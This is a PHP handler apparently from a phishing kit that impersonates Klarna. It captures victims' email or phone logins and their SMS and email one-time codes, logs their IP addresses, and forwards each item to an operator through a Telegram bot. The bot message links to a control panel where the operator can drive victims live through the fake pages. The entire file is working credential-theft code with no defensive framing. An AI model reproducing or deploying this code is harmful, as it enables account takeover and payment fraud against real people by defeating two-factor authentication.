<?php
@session_start();
@error_reporting(0);
@ini_set('display_errors', 0);
require_once "functions.php";
include "config.php";

$ip = get_client_ip();

$protocol = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') || $_SERVER['SERVER_PORT'] == 443 ? "https://" : "http://";
$link_panel = $protocol . $_SERVER['HTTP_HOST'] . dirname($_SERVER['REQUEST_URI']) . "/control-panel/panel.php?id_user=$ip";

function sendTelegram($apiToken, $chatid, $message, $link_panel, $ip) {
    $keyboard = json_encode(array(
        "inline_keyboard" => array(
            array(
                array("text" => " Control Panel [$ip]", "url" => "$link_panel")
            )
        )
    ));

    $parameters = array(
        "chat_id" => $chatid,
        "text" => $message,
        "reply_markup" => $keyboard
    );

    $url = "https://api.telegram.org/bot{$apiToken}/sendMessage";
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $parameters);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    @curl_exec($ch);
    curl_close($ch);
}

if (isset($_POST['step']) && $_POST['step'] == 'login') {
    $emailOrPhone = isset($_POST['emailOrPhone']) ? $_POST['emailOrPhone'] : '';

    if (empty($emailOrPhone)) {
        header("Location: index.php");
        exit();
    }

    update_user_data('data_1', $emailOrPhone);
    update_current_page("Login Submitted");

    $message = " [:: KLARNA LOGIN ::] \n";
    $message .= " IP: $ip\n";
    $message .= " EMAIL/PHONE: $emailOrPhone\n";
    $message .= " TIME: " . date("H:i:s - d/m/Y") . "\n";

    sendTelegram($apiToken, $chatid, $message, $link_panel, $ip);
    header("Location: loading.php");
    exit();
}

elseif (isset($_POST['step']) && ($_POST['step'] == 'otp' || $_POST['step'] == 'otp-error')) {
    $otp_code = isset($_POST['otp_code']) ? $_POST['otp_code'] : '';
    $type = ($_POST['step'] == 'otp-error') ? "ERROR" : "INFO";

    if (empty($otp_code)) {
        header("Location: otp.php");
        exit();
    }

    update_user_data('data_2', $otp_code);
    update_current_page("OTP Submitted");

    $message = " [:: KLARNA OTP SMS $type ::] \n";
    $message .= " IP: $ip\n";
    $message .= " CODE: $otp_code\n";
    $message .= " TIME: " . date("H:i:s - d/m/Y") . "\n";

    sendTelegram($apiToken, $chatid, $message, $link_panel, $ip);
    header("Location: loading.php");
    exit();
}

elseif (isset($_POST['step']) && ($_POST['step'] == 'otp-mail' || $_POST['step'] == 'otp-mail-error')) {
    $otp_code = isset($_POST['otp_code']) ? $_POST['otp_code'] : '';
    $type = ($_POST['step'] == 'otp-mail-error') ? "ERROR" : "INFO";

    if (empty($otp_code)) {
        header("Location: otp-mail.php");
        exit();
    }

    update_user_data('data_3', $otp_code);
    update_current_page("OTP Mail Submitted");

    $message = " [:: KLARNA OTP MAIL $type ::] \n";
    $message .= " IP: $ip\n";
    $message .= " CODE: $otp_code\n";
    $message .= " TIME: " . date("H:i:s - d/m/Y") . "\n";

    sendTelegram($apiToken, $chatid, $message, $link_panel, $ip);
    header("Location: loading.php");
    exit();
}

header("Location: index.php");
exit();
?>
